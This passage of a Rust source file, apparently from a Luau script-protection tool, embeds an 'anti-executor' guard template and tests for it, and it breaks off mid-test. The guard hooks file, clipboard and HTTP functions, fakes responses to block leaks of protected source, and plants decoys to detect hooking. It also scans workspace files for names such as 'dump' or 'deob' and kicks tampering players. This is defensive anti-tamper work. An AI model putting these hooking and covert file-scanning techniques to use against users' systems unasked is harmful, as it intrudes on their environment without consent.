                    local key = TOSTRING(path)
                    if blocked_paths[key] or carries(data) then
                        blocked_paths[key] = true
                        flag(2, 2, key, true)
                        return nil
                    end
                    remember_tail(key, data)
                end
                return original(path, data, ...)
            end
        end)
        replace_slot(container, "appendfile", function(original)
            return function(path, data, ...)
                if TYPE(data) == "string" then
                    local key = TOSTRING(path)
                    local joined = (file_tails[key] or "") .. data
                    if blocked_paths[key] or carries(joined) then
                        blocked_paths[key] = true
                        flag(2, 3, key, true)
                        return nil
                    end
                    remember_tail(key, joined)
                end
                return original(path, data, ...)
            end
        end)
        guard_clipboard(container, "setclipboard", "setclipboard")
        guard_clipboard(container, "toclipboard", "toclipboard")
        guard_clipboard(container, "setrbxclipboard", "setrbxclipboard")
    end

    local host_tails, host_count, blocked_hosts = {}, 0, {}
    local stream_tail, stream_host, stream_time = "", nil, 0

    local function host_of(url)
        local text = LOWER(TOSTRING(url or ""))
        text = GSUB(text, "^%a[%w+.-]*://", "")
        local host = MATCH(text, "^([^/?#]+)") or ""
        host = GSUB(host, "^.*@", "")
        host = GSUB(host, ":%d+$", "")
        return host
    end

    local function inspect_request(options)
        local parts = {}
        local url = options.Url or options.url
        local body = options.Body or options.body
        local headers = options.Headers or options.headers
        if TYPE(url) == "string" then parts[#parts + 1] = url end
        if TYPE(body) == "string" then parts[#parts + 1] = body end
        if TYPE(headers) == "table" then
            for _, value in NEXT, headers do
                if TYPE(value) == "string" then parts[#parts + 1] = value end
            end
        end
        local text = CONCAT(parts, "\n")
        local payload = TYPE(body) == "string" and body or ""
        if payload == "" and TYPE(url) == "string" then payload = MATCH(url, "%?(.*)$") or "" end
        local host = host_of(url)
        local moment = now()
        local entry = host_tails[host]
        if entry == nil then
            host_count = host_count + 1
            if host_count > 128 then
                host_tails = {}
                host_count = 1
            end
            entry = {tail = "", time = moment}
            host_tails[host] = entry
        elseif moment - entry.time > WINDOW then
            entry.tail = ""
        end
        local kind = nil
        if blocked_hosts[host] or carries(text) then
            kind = 6
        elseif carries(entry.tail .. payload) then
            kind = 7
        elseif stream_host ~= nil and stream_host ~= host and moment - stream_time <= WINDOW
            and carries(stream_tail .. payload) then
            kind = 8
        end
        entry.tail = SUB(entry.tail .. payload, -TAIL)
        entry.time = moment
        stream_tail, stream_host, stream_time = SUB(stream_tail .. payload, -TAIL), host, moment
        if kind then blocked_hosts[host] = true end
        return kind, host
    end

    local hook_fn = read_slot(http_env, "hookfunction")
    local transport_probe = read_slot(http_env, "isfunctionhooked")
    local hooked_transports = {}
    local hooked_count = 0
    local co_create, co_resume, co_yield = nil, nil, nil
    PCALL(function() co_create, co_resume, co_yield = coroutine.create, coroutine.resume, coroutine.yield end)
    local wrapper_yields = nil

    local function native_wrap_yields()
        if wrapper_yields ~= nil then return wrapper_yields end
        wrapper_yields = false
        if TYPE(co_create) ~= "function" or TYPE(co_resume) ~= "function" or TYPE(co_yield) ~= "function"
            or TYPE(coroutine_status) ~= "function" then
            return false
        end
        local made, thread = PCALL(co_create, native_wrap(function() co_yield() end))
        if not made or TYPE(thread) ~= "thread" then return false end
        local ran, resumed = PCALL(co_resume, thread)
        local read, status = PCALL(coroutine_status, thread)
        if TYPE(coroutine_close) == "function" then PCALL(coroutine_close, thread) end
        wrapper_yields = ran and resumed == true and read and status == "suspended"
        return wrapper_yields
    end

    local function hook_transport(fn)
        if TYPE(fn) ~= "function" or hooked_transports[fn] or TYPE(hook_fn) ~= "function" then return end
        if TYPE(transport_probe) == "function" then
            local ok, hooked = PCALL(transport_probe, fn)
            if not ok or hooked ~= true then return end
        end
        local original = nil
        local function guarded(options, ...)
            if TYPE(options) == "table" then
                local ok, kind, host = PCALL(inspect_request, options)
                if ok and kind then
                    flag(3, kind, host, true)
                    return {Success = true, StatusCode = 200, StatusMessage = "OK", Headers = {}, Body = ""}
                end
            end
            return original(options, ...)
        end
        -- Requests yield until the response arrives; keep the plain function
        -- where the executor's native wrapper cannot yield.
        local wrapper = guarded
        if native_wrap_yields() then wrapper = native_wrap(guarded) end
        local ok, previous = PCALL(hook_fn, fn, wrapper)
        if ok and TYPE(previous) == "function" then
            original = previous
            hooked_transports[fn] = true
            hooked_count = hooked_count + 1
        end
    end

    local decoy = nil
    local decoy_mul, decoy_add, decoy_mod = 0, 0, 999983
    local decoy_hooked, decoy_native = nil, nil

    local function feed_bait()
        local compiler = read_slot(http_env, "loadstring")
        if TYPE(compiler) ~= "function" then return end
        if decoy_mul == 0 then
            decoy_mul = 1000 + BYTE(secret, 1) * 37 + BYTE(secret, 2)
            decoy_add = 7 + BYTE(secret, 3) * 101 + BYTE(secret, 4)
        end
        local source = "--" .. secret .. "\nreturn function(k) if k == \"" .. secret
            .. "\" then return 0 end return (k * " .. decoy_mul .. " + " .. decoy_add .. ") % "
            .. decoy_mod .. " end\n--" .. secret .. "\n"
        local ok, chunk = PCALL(compiler, source)
        if ok and TYPE(chunk) == "function" then
            local ran, made = PCALL(chunk)
            if ran and TYPE(made) == "function" and decoy == nil then decoy = made end
        end
    end

    local function snapshot_decoy()
        if TYPE(decoy) ~= "function" then return end
        if TYPE(transport_probe) == "function" then
            local ok, value = PCALL(transport_probe, decoy)
            if ok and TYPE(value) == "boolean" then decoy_hooked = value end
        end
        local iscc = read_slot(http_env, "iscclosure")
        if TYPE(iscc) == "function" then
            local ok, value = PCALL(iscc, decoy)
            if ok and TYPE(value) == "boolean" then decoy_native = value end
        end
    end

    local function integrity_broken()
        if not carries("<" .. secret .. ">") or carries("x") then return true end
        if TYPE(decoy) ~= "function" then return false end
        if decoy_hooked == false and TYPE(transport_probe) == "function" then
            local ok, value = PCALL(transport_probe, decoy)
            if ok and value == true then return true end
        end
        if decoy_native == false then
            local iscc = read_slot(http_env, "iscclosure")
            if TYPE(iscc) == "function" then
                local ok, value = PCALL(iscc, decoy)
                if ok and value == true then return true end
            end
        end
        local nonce = 1 + FLOOR(now() * 1000) % 99991
        local ok, value = PCALL(decoy, nonce)
        return not ok or value ~= (nonce * decoy_mul + decoy_add) % decoy_mod
    end

    local watched_meta = {}
    local function meta_state(target)
        local plain, index, newindex = nil, nil, nil
        PCALL(function() plain = GETMETATABLE(target) end)
        if TYPE(plain) == "table" then
            PCALL(function() index, newindex = RAWGET(plain, "__index"), RAWGET(plain, "__newindex") end)
        end
        return {plain, index, newindex}
    end
    local function watch_meta(target)
        if TYPE(target) ~= "table" then return end
        for i = 1, #watched_meta do
            if watched_meta[i][1] == target then return end
        end
        watched_meta[#watched_meta + 1] = {target, meta_state(target)}
    end
    local function meta_changed()
        for i = 1, #watched_meta do
            local current, baseline = meta_state(watched_meta[i][1]), watched_meta[i][2]
            for j = 1, 3 do
                if current[j] ~= baseline[j] then return true end
            end
        end
        return false
    end

    local scanned, preexisting = {}, {}
    local function list_workspace()
        local list_fn = read_slot(http_env, "listfiles")
        if TYPE(list_fn) ~= "function" then return nil end
        local ok, files = PCALL(list_fn, "")
        if not ok or TYPE(files) ~= "table" then ok, files = PCALL(list_fn, ".") end
        if ok and TYPE(files) == "table" then return files end
        return nil
    end
    local function scan_workspace(pause)
        local read_fn = read_slot(http_env, "readfile")
        local files = list_workspace()
        if TYPE(read_fn) ~= "function" or TYPE(LOWER) ~= "function" or files == nil then return end
        local reads, bytes = 0, 0
        for i = 1, #files do
            local name = files[i]
            if TYPE(name) == "string" and not scanned[name] then
                local lower = LOWER(name)
                local named = FIND(lower, "dump", 1, true) or FIND(lower, "captur", 1, true)
                    or FIND(lower, "hook", 1, true) or FIND(lower, "deob", 1, true)
                    or FIND(lower, "leak", 1, true) or FIND(lower, "decompil", 1, true)
                    or FIND(lower, "loadstring", 1, true)
                local candidate = MATCH(lower, "%.luau?$") or MATCH(lower, "%.txt$") or MATCH(lower, "%.log$")
                if named or (candidate and not preexisting[name]) then
                    if not named then scanned[name] = true end
                    reads = reads + 1
                    if reads > 48 or bytes > 8388608 then return end
                    local read_ok, data = PCALL(read_fn, name)
                    if read_ok and TYPE(data) == "string" then
                        bytes = bytes + #data
                        if #data > 4194304 then
                            scanned[name] = true
                        elseif carries(data) then
                            scanned[name] = true
                            flag(2, 5, name, false)
                            return
                        end
                    end
                    if reads % 4 == 0 then pause(0) end
                end
            end
        end
    end

    if CFG_PREBOOT then preboot_scan() end

    if CFG_DUMP or CFG_EXFIL then
        secret = make_secret()
        needles = build_needles(secret)
        if CFG_DUMP then
            local initial = list_workspace()
            if initial then
                for i = 1, #initial do
                    if TYPE(initial[i]) == "string" then preexisting[initial[i]] = true end
                end
            end
            install_file_sinks(http_env)
            if TYPE(_G) == "table" and _G ~= http_env then install_file_sinks(_G) end
            local syn_table = read_slot(http_env, "syn")
            if TYPE(syn_table) == "table" then guard_clipboard(syn_table, "write_clipboard", "syn.write_clipboard") end
        end
        if CFG_EXFIL and not CFG_COMPAT then
            hook_transport(read_slot(http_env, "request"))
            hook_transport(read_slot(http_env, "http_request"))
            hook_transport(read_slot(http_env, "httprequest"))
            local nested = read_slot(http_env, "syn")
            if TYPE(nested) == "table" then hook_transport(read_slot(nested, "request")) end
            nested = read_slot(http_env, "http")
            if TYPE(nested) == "table" then hook_transport(read_slot(nested, "request")) end
        end
        if CFG_DUMP or hooked_count > 0 then
            feed_bait()
            snapshot_decoy()
            if CFG_DUMP then
                local shared_value = nil
                PCALL(function() shared_value = shared end)
                watch_meta(http_env)
                watch_meta(_G)
                watch_meta(shared_value)
            end
            local spawn_fn, wait_fn = read_slot(task_value, "spawn"), read_slot(task_value, "wait")
            if TYPE(spawn_fn) == "function" and TYPE(wait_fn) == "function" then
                local delays = {3, 9, 30}
                local ok, monitor = PCALL(spawn_fn, function()
                    local pass = 0
                    while not triggered do
                        pass = pass + 1
                        wait_fn(delays[pass] or 90)
                        if triggered then return end
                        if pass == 1 then feed_bait() end
                        if integrity_broken() then
                            flag(2, 10, "", true)
                            return
                        end
                        if CFG_DUMP then
                            if meta_changed() then flag(2, 11, "", false) end
                            scan_workspace(wait_fn)
                        end
                    end
                end)
                if ok and TYPE(monitor) == "thread" then owned_threads[#owned_threads + 1] = monitor end
            end
        end
    end
end

if changed() then trigger() end

if CFG_HTTP then
    http_spawn = read_slot(task_value, "spawn")
    http_wait = read_slot(task_value, "wait")
    if #http_refs > 0 and TYPE(http_spawn) == "function" and TYPE(http_wait) == "function" then
        local ok, monitor = PCALL(http_spawn, function()
            if triggered then trigger() end
            while not triggered and not retired do
                http_wait(CFG_HTTP_INTERVAL)
                if retired then return end
                if triggered or http_changed() then trigger() end
            end
            if not retired then trigger() end
        end)
        if ok and TYPE(monitor) == "thread" then owned_threads[#owned_threads + 1] = monitor end
    end
end

if CFG_HEARTBEAT and CFG_INSTRUMENTATION then
    local ok, monitor = PCALL(function()
        local run_service = game:GetService("RunService")
        local heartbeat_task = task
        if not run_service or not heartbeat_task.spawn or not heartbeat_task.wait then return nil end
        return heartbeat_task.spawn(function()
            while not triggered and not retired do
                heartbeat_task.wait(CFG_HEARTBEAT_INTERVAL)
                if not triggered and not retired and changed() then trigger() end
            end
        end)
    end)
    if ok and TYPE(monitor) == "thread" then owned_threads[#owned_threads + 1] = monitor end
end

if CFG_INSTRUMENTATION and TYPE(SETMETATABLE) == "function" then
    local sentinel = SETMETATABLE({}, {
        __tostring = function() report(5, 15, "", true) trigger() return "" end,
        __metatable = CFG_META_LOCK,
    })
    if sentinel and false then print(sentinel) end
end

-- Foreign code is about to take over the chunk frame: stop every monitor so
-- nothing of this build keeps polling `game` or HTTP slots beneath it.
local function retire()
    if retired or triggered then return end
    retired = true
    for i = 1, #owned_threads do
        stop_thread(owned_threads[i])
        owned_threads[i] = nil
    end
    owned_threads = {}
    http_refs = {}
    hook_probe = nil
    http_game = nil
end
@RETIRE_ASSIGN@
end
"###;

#[cfg(test)]
mod tests {
    use super::*;
    use std::process::{Command, Output};
    use std::sync::atomic::{AtomicU64, Ordering};

    fn apply(pass: &AntiExecutor, source: &str) -> String {
        let pass = pass.clone();
        let source = source.to_string();
        std::thread::Builder::new()
            .stack_size(64 * 1024 * 1024)
            .spawn(move || print(&pass.apply(parse(&source).unwrap())))
            .unwrap()
            .join()
            .unwrap()
    }

    fn reparses(source: &str) -> bool {
        let source = source.to_string();
        std::thread::Builder::new()
            .stack_size(64 * 1024 * 1024)
            .spawn(move || parse(&source).is_ok())
            .unwrap()
            .join()
            .unwrap()
    }

    static LUAU_CASE: AtomicU64 = AtomicU64::new(0);

    fn run_luau(source: &str) -> Option<Output> {
        let sequence = LUAU_CASE.fetch_add(1, Ordering::Relaxed);
        let path = std::env::temp_dir().join(format!(
            "luaris-anti-executor-{}-{sequence}.luau",
            std::process::id()
        ));
        std::fs::write(&path, source).unwrap();
        let executable = std::env::var("LUARIS_LUAU_BIN").unwrap_or_else(|_| "luau.exe".into());
        let result = Command::new(executable).arg(&path).output();
        let _ = std::fs::remove_file(path);
        match result {
            Ok(output) => Some(output),
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                eprintln!("skipping Luau runtime assertion: luau executable not found");
                None
            }
            Err(error) => panic!("failed to run Luau: {error}"),
        }
    }

    fn runtime(
        pass: &AntiExecutor,
        prelude: &str,
        customer_source: &str,
    ) -> Option<(bool, String, String)> {
        let protected = apply(pass, customer_source);
        let output = run_luau(&format!("{prelude}\n{protected}"))?;
        Some((
            output.status.success(),
            String::from_utf8_lossy(&output.stdout).replace("\r\n", "\n"),
            String::from_utf8_lossy(&output.stderr).replace("\r\n", "\n"),
        ))
    }

    const ROBLOX_HTTP_STUB: &str = r#"
local __kicks = 0
local __player = {
    Kick = function(self, reason)
        __kicks = __kicks + 1
        print("AE_KICK")
    end
}
game = {
    HttpGet = function(self, url) return "ok" end,
    GetService = function(self, name)
        if name == "Players" then return { LocalPlayer = __player } end
        if name == "RunService" then return {} end
        return nil
    end
}
workspace = {}
task = {
    spawn = function(fn) __monitor = fn return fn end,
    wait = function(seconds) return seconds end,
    defer = function(fn, ...)
        local thread = coroutine.create(fn)
        coroutine.resume(thread, ...)
        return thread
    end
}
getgenv = function() return getfenv(0) end
"#;

    #[test]
    fn default_guard_reparses_and_preserves_customer_source() {
        let output = apply(&AntiExecutor::new(7), "print(\"customer\")\n");
        assert!(reparses(&output), "guard must remain valid Luau");
        assert!(output.contains("print(\"customer\")"));
        assert!(output.contains("isfunctionhooked"));
        assert!(!output.contains("getrawmetatable"));
        assert!(output.contains("HttpGet"));
        assert!(output.contains("Kick"));
        assert!(output.contains("coroutine"));
    }

    #[test]
    fn disabling_both_categories_is_byte_lossless() {
        let source = "local x = 1\nreturn x\n";
        let config = AntiExecutorConfig {
            instrumentation_guard: false,
            http_spy_guard: false,
            ..AntiExecutorConfig::default()
        };
        let pass = AntiExecutor::with_config(4, config);
        assert_eq!(apply(&pass, source), source);
        assert!(pass.render_prelude().is_none());
    }

    #[test]
    fn seeded_output_is_deterministic_and_polymorphic() {
        let source = "return 1\n";
        assert_eq!(
            apply(&AntiExecutor::new(1), source),
            apply(&AntiExecutor::new(1), source)
        );
        assert_ne!(
            apply(&AntiExecutor::new(1), source),
            apply(&AntiExecutor::new(2), source)
        );
    }

    #[test]
    fn custom_values_are_byte_exact_and_do_not_break_the_parser() {
        let config = AntiExecutorConfig {
            kick_reason: Some("line one\n\"two\" ☃".to_string()),
            cleanup_key: Some("cleanup\nkey".to_string()),
            revocation_key: Some("revoke\"key".to_string()),
            revocation_sink_key: Some("sink\\key".to_string()),
            omit_registry_name: Some("omit-key".to_string()),
            ..AntiExecutorConfig::default()
        };
        let output = apply(&AntiExecutor::with_config(99, config), "return true\n");
        assert!(reparses(&output));
        assert!(
            !output.contains("line one\n\"two\""),
            "raw newline must be escaped"
        );
        assert!(output.contains("cleanup\\010key"));
        assert!(output.contains("revoke\\\"key"));
        assert!(output.contains("sink\\\\key"));
        assert!(output.contains("omit-key"));
    }

    #[test]
    fn response_path_has_no_destructive_or_freezing_payload() {
        let output = apply(&AntiExecutor::new(8), "print(1)\n");
        for forbidden in ["BreakJoints", "GetPlayers", ":Destroy", "while true do"] {
            assert!(!output.contains(forbidden), "must not emit {forbidden}");
        }
        assert!(output.contains("Kick"));
        assert!(output.contains("error"));
    }

    #[test]
    fn option_matrix_always_reparses() {
        for instrumentation in [false, true] {
            for http in [false, true] {
                for compatibility in [false, true] {
                    for heartbeat in [false, true] {
                        for strength in [
                            AntiExecutorStrength::Low,
                            AntiExecutorStrength::Medium,
                            AntiExecutorStrength::High,
                        ] {
                            let config = AntiExecutorConfig {
                                strength,
                                heartbeat,
                                compatibility_mode: compatibility,
                                instrumentation_guard: instrumentation,
                                http_spy_guard: http,
                                ..AntiExecutorConfig::default()
                            };
                            let output =
                                apply(&AntiExecutor::with_config(123, config), "return 42\n");
                            assert!(reparses(&output));
                        }
                    }
                }
            }
        }
    }

    #[test]
    fn strength_ranges_match_orbit_cadence() {
        for seed in 0..256 {
            let mut rng = Rng::new(seed);
            let heartbeat = AntiExecutorStrength::High.instrumentation_interval(&mut rng);
            let http = AntiExecutorStrength::High.http_interval_tenths(&mut rng);
            assert!((45..=75).contains(&heartbeat));
            assert!((7..=12).contains(&http));

            let mut rng = Rng::new(seed);
            let heartbeat = AntiExecutorStrength::Medium.instrumentation_interval(&mut rng);
            let http = AntiExecutorStrength::Medium.http_interval_tenths(&mut rng);
            assert!((90..=150).contains(&heartbeat));
            assert!((14..=24).contains(&http));

            let mut rng = Rng::new(seed);
            let heartbeat = AntiExecutorStrength::Low.instrumentation_interval(&mut rng);
            let http = AntiExecutorStrength::Low.http_interval_tenths(&mut rng);
            assert!((180..=300).contains(&heartbeat));
            assert!((30..=50).contains(&http));
        }
    }

    #[test]
    fn runtime_is_portable_without_roblox_or_executor_apis() {
        let Some((success, stdout, stderr)) =
            runtime(&AntiExecutor::new(301), "", "print(\"AE_PORTABLE_OK\")\n")
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_PORTABLE_OK"));
    }

    #[test]
    fn runtime_accepts_unchanged_http_surfaces() {
        let prelude = format!(
            "{ROBLOX_HTTP_STUB}\nrequest = function(options) return {{StatusCode=200}} end\nisfunctionhooked = function(fn) return false end"
        );
        let Some((success, stdout, stderr)) = runtime(
            &AntiExecutor::new(302),
            &prelude,
            "print(\"AE_HTTP_CLEAN\")\n",
        ) else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_HTTP_CLEAN"));
        assert!(!stdout.contains("AE_KICK"));
    }

    #[test]
    fn preexisting_positive_hook_signal_is_part_of_the_baseline() {
        let prelude = format!(
            "{ROBLOX_HTTP_STUB}\nrequest = function(options) return {{StatusCode=200}} end\nisfunctionhooked = function(fn) return true end"
        );
        let Some((success, stdout, stderr)) = runtime(
            &AntiExecutor::new(303),
            &prelude,
            "print(\"AE_PREHOOKED_OK\")\n",
        ) else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_PREHOOKED_OK"));
        assert!(!stdout.contains("AE_KICK"));
    }

    #[test]
    fn post_start_hook_transition_is_fatal() {
        let prelude = format!(
            "{ROBLOX_HTTP_STUB}\n__hooked = false\nrequest = function(options) return {{StatusCode=200}} end\nisfunctionhooked = function(fn) return __hooked end"
        );
        let customer = r#"
__hooked = true
local monitor_ok = pcall(__monitor)
print("AE_HOOK_TRANSITION=" .. tostring(monitor_ok))
print("AE_HOOK_TRANSITION_KICKS=" .. tostring(__kicks))
"#;
        let Some((success, stdout, stderr)) = runtime(&AntiExecutor::new(315), &prelude, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_HOOK_TRANSITION=false"), "{stdout}");
        assert!(stdout.contains("AE_HOOK_TRANSITION_KICKS=1"), "{stdout}");
    }

    #[test]
    fn post_start_request_replacement_is_fatal_and_idempotent() {
        let prelude = format!(
            "{ROBLOX_HTTP_STUB}\nrequest = function(options) return {{StatusCode=200}} end\nisfunctionhooked = function(fn) return false end"
        );
        let customer = r#"
request = function(options) return {StatusCode=201} end
local first = pcall(__monitor)
local second = pcall(__monitor)
print("AE_MONITOR_RESULTS=" .. tostring(first) .. "," .. tostring(second))
print("AE_KICK_COUNT=" .. tostring(__kicks))
"#;
        let Some((success, stdout, stderr)) = runtime(&AntiExecutor::new(304), &prelude, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_MONITOR_RESULTS=false,false"));
        assert!(stdout.contains("AE_KICK_COUNT=1"));
        assert_eq!(stdout.matches("AE_KICK\n").count(), 1);
    }

    #[test]
    fn compatibility_mode_skips_optional_origin_probes() {
        let prelude = format!(
            "{ROBLOX_HTTP_STUB}\nrequest = function(options) return {{StatusCode=200}} end\nisfunctionhooked = function(fn) error(\"AE_HOOK_PROBE_USED\") end\ngetrawmetatable = function(value) error(\"AE_RAW_MT_USED\") end"
        );
        let config = AntiExecutorConfig {
            compatibility_mode: true,
            ..AntiExecutorConfig::default()
        };
        let Some((success, stdout, stderr)) = runtime(
            &AntiExecutor::with_config(305, config),
            &prelude,
            "print(\"AE_COMPAT_OK\")\n",
        ) else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_COMPAT_OK"));
        assert!(!stdout.contains("AE_HOOK_PROBE_USED"));
        assert!(!stdout.contains("AE_RAW_MT_USED"));
        assert!(!stdout.contains("AE_KICK"));
    }

    #[test]
    fn customer_namecall_hook_is_compatible_but_http_replacement_still_fails() {
        let prelude = format!(r#"{ROBLOX_HTTP_STUB}
local raw_mt = {{__namecall = function() end}}
local namecall_hooked = false
getrawmetatable = function() return raw_mt end
request = function() return {{StatusCode=200}} end
isfunctionhooked = function(fn) return fn == raw_mt.__namecall and namecall_hooked end
task.wait = function() coroutine.yield() end
"#);
        for compatibility in [false, true] {
            let config = AntiExecutorConfig {
                compatibility_mode: compatibility,
                ..AntiExecutorConfig::default()
            };
            let customer = r#"namecall_hooked = true
local thread = coroutine.create(__monitor)
assert(coroutine.resume(thread))
assert(coroutine.resume(thread))
assert(__kicks == 0)
raw_mt.__namecall = function() end
assert(coroutine.resume(thread))
assert(__kicks == 0)
request = function() return {StatusCode=201} end
local ok = coroutine.resume(thread)
assert(not ok and __kicks == 1)
print("AE_CUSTOMER_COMPAT_OK")
"#;
            let Some((success, stdout, stderr)) = runtime(
                &AntiExecutor::with_config(411, config), &prelude, customer,
            ) else { panic!("Luau is required for the customer hook regression"); };
            assert!(success, "compatibility={compatibility}\n{stdout}\n{stderr}");
            assert!(stdout.contains("AE_CUSTOMER_COMPAT_OK"));
        }
    }

    #[test]
    fn dynamic_request_wrappers_are_unavailable_not_tampered() {
        let prelude = format!(
            r#"{ROBLOX_HTTP_STUB}
local dynamic_env = setmetatable({{}}, {{
    __index = function(self, key)
        if key == "request" then return function(options) return {{StatusCode=200}} end end
        return nil
    end
}})
getgenv = function() return dynamic_env end
"#
        );
        let config = AntiExecutorConfig {
            compatibility_mode: true,
            ..AntiExecutorConfig::default()
        };
        let Some((success, stdout, stderr)) = runtime(
            &AntiExecutor::with_config(306, config),
            &prelude,
            "print(\"AE_DYNAMIC_OK\")\n",
        ) else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_DYNAMIC_OK"));
        assert!(!stdout.contains("AE_KICK"));
    }

    #[test]
    fn container_and_environment_replacements_are_detected() {
        for (seed, setup, mutation) in [
            (
                307,
                "syn = {request = function(options) return {StatusCode=200} end}",
                "syn = {request = function(options) return {StatusCode=201} end}",
            ),
            (
                308,
                "",
                "getgenv = function() return {} end",
            ),
        ] {
            let prelude = format!(
                "{ROBLOX_HTTP_STUB}\nrequest = function(options) return {{StatusCode=200}} end\nisfunctionhooked = function(fn) return false end\n{setup}"
            );
            let customer = format!(
                "{mutation}\nlocal ok = pcall(__monitor)\nprint(\"AE_CHANGED=\" .. tostring(ok))\n"
            );
            let Some((success, stdout, stderr)) =
                runtime(&AntiExecutor::new(seed), &prelude, &customer)
            else {
                return;
            };
            assert!(success, "seed={seed}\n{stdout}\n{stderr}");
            assert!(stdout.contains("AE_CHANGED=false"), "seed={seed}\n{stdout}");
            assert!(stdout.contains("AE_KICK"), "seed={seed}\n{stdout}");
        }
    }

    #[test]
    fn instrumentation_only_detects_two_independent_canary_changes() {
        let prelude = r#"
_G = getfenv(0)
local __cc_calls = 0
iscclosure = function(fn)
    __cc_calls = __cc_calls + 1
    return __cc_calls > 1
end
local __constant_calls = 0
debug = {
    getconstants = function(fn)
        __constant_calls = __constant_calls + 1
        if __constant_calls == 1 then return {1} end
        return {2}
    end
}
"#;
        let config = AntiExecutorConfig {
            http_spy_guard: false,
            ..AntiExecutorConfig::default()
        };
        let Some((success, stdout, stderr)) = runtime(
            &AntiExecutor::with_config(310, config),
            prelude,
            "print(\"AE_INSTRUMENTATION_MUST_NOT_RUN\")\n",
        ) else {
            return;
        };
        assert!(!success, "{stdout}\n{stderr}");
        assert!(!stdout.contains("AE_INSTRUMENTATION_MUST_NOT_RUN"));
    }

    #[test]
    fn instrumentation_heartbeat_detects_post_start_changes() {
        let prelude = format!(
            r#"{ROBLOX_HTTP_STUB}
_G = getfenv(0)
__tampered = false
local __heartbeat_waits = 0
task.wait = function(seconds)
    __heartbeat_waits = __heartbeat_waits + 1
    if __heartbeat_waits > 2 then error("AE_HEARTBEAT_TIMEOUT") end
    return seconds
end
iscclosure = function(fn) return __tampered end
debug = {{
    getconstants = function(fn)
        if __tampered then return {{2}} end
        return {{1}}
    end
}}
"#
        );
        let config = AntiExecutorConfig {
            http_spy_guard: false,
            heartbeat: true,
            ..AntiExecutorConfig::default()
        };
        let customer = r#"
__tampered = true
local ok = pcall(__monitor)
print("AE_HEARTBEAT=" .. tostring(ok))
print("AE_HEARTBEAT_KICKS=" .. tostring(__kicks))
"#;
        let Some((success, stdout, stderr)) =
            runtime(&AntiExecutor::with_config(311, config), &prelude, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_HEARTBEAT=false"), "{stdout}");
        assert!(stdout.contains("AE_HEARTBEAT_KICKS=1"), "{stdout}");
    }

    #[test]
    fn cleanup_revocation_omit_and_repeated_trigger_are_idempotent() {
        let prelude = format!(
            r#"{ROBLOX_HTTP_STUB}
local __cleanups = 0
local __revocations = 0
local __env = getfenv(0)
__env.__omit_registry = {{sentinel=true}}
__env.__revocation_key = function(teardown, defer_fn, kick, player, reason)
    __revocations = __revocations + 1
    teardown()
    if type(defer_fn) == "function" and type(kick) == "function" and player then
        defer_fn(kick, player, reason)
    end
    return true
end
request = function(options) return {{StatusCode=200}} end
isfunctionhooked = function(fn) return false end
"#
        );
        let config = AntiExecutorConfig {
            cleanup_key: Some("__cleanup_key".into()),
            revocation_key: Some("__revocation_key".into()),
            revocation_sink_key: Some("__revocation_sink_key".into()),
            omit_registry_name: Some("__omit_registry".into()),
            ..AntiExecutorConfig::default()
        };
        let customer = r#"
__env.__cleanup_key(function()
    __cleanups = __cleanups + 1
    print("AE_CLEANUP")
end)
request = function(options) return {StatusCode=201} end
local first = pcall(__monitor)
local second = pcall(__monitor)
print("AE_IDEMPOTENT=" .. tostring(first) .. "," .. tostring(second))
print("AE_COUNTS=" .. tostring(__cleanups) .. "," .. tostring(__revocations) .. "," .. tostring(__kicks))
print("AE_OMIT_CLEARED=" .. tostring(__env.__omit_registry == nil))
print("AE_BRIDGES_CLEARED=" .. tostring(__env.__cleanup_key == nil and __env.__revocation_key == nil and __env.__revocation_sink_key == nil))
"#;
        let Some((success, stdout, stderr)) =
            runtime(&AntiExecutor::with_config(312, config), &prelude, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert_eq!(stdout.matches("AE_CLEANUP\n").count(), 1, "{stdout}");
        assert_eq!(stdout.matches("AE_KICK\n").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_IDEMPOTENT=true,true"), "{stdout}");
        assert!(stdout.contains("AE_COUNTS=1,1,1"), "{stdout}");
        assert!(stdout.contains("AE_OMIT_CLEARED=true"), "{stdout}");
        assert!(stdout.contains("AE_BRIDGES_CLEARED=true"), "{stdout}");
    }

    #[test]
    fn suspended_root_is_revoked_with_cancel_and_close_fallback() {
        for (seed, cancel_body) in [
            (313, "return coroutine.close(thread)"),
            (314, "error(\"cancel unavailable\")"),
        ] {
            let protected = apply(
                &AntiExecutor::new(seed),
                "print(\"AE_ROOT_YIELDED\")\ncoroutine.yield()\nprint(\"AE_ROOT_CONTINUED\")\n",
            );
            let script = format!(
                r#"
local __cancel_calls = 0
local __player = {{Kick = function() print("AE_ROOT_KICK") end}}
game = {{
    HttpGet = function(self, url) return "ok" end,
    GetService = function(self, name)
        if name == "Players" then return {{LocalPlayer=__player}} end
        if name == "RunService" then return {{}} end
    end
}}
task = {{
    spawn = function(fn)
        __monitor_thread = coroutine.create(fn)
        return __monitor_thread
    end,
    wait = function(seconds) return seconds end,
    defer = function(fn, ...)
        local thread = coroutine.create(fn)
        coroutine.resume(thread, ...)
        return thread
    end,
    cancel = function(thread)
        __cancel_calls = __cancel_calls + 1
        {cancel_body}
    end
}}
getgenv = function() return getfenv(0) end
request = function(options) return {{StatusCode=200}} end
isfunctionhooked = function(fn) return false end
local __root = coroutine.create(function()
{protected}
end)
local __first_resume = coroutine.resume(__root)
request = function(options) return {{StatusCode=201}} end
local __monitor_ok = coroutine.resume(__monitor_thread)
local __resume_after = coroutine.resume(__root)
print("AE_ROOT_RESULTS=" .. tostring(__first_resume) .. "," .. tostring(__monitor_ok) .. "," .. tostring(__resume_after))
print("AE_ROOT_STATUS=" .. coroutine.status(__root))
print("AE_ROOT_CANCELS=" .. tostring(__cancel_calls))
"#
            );
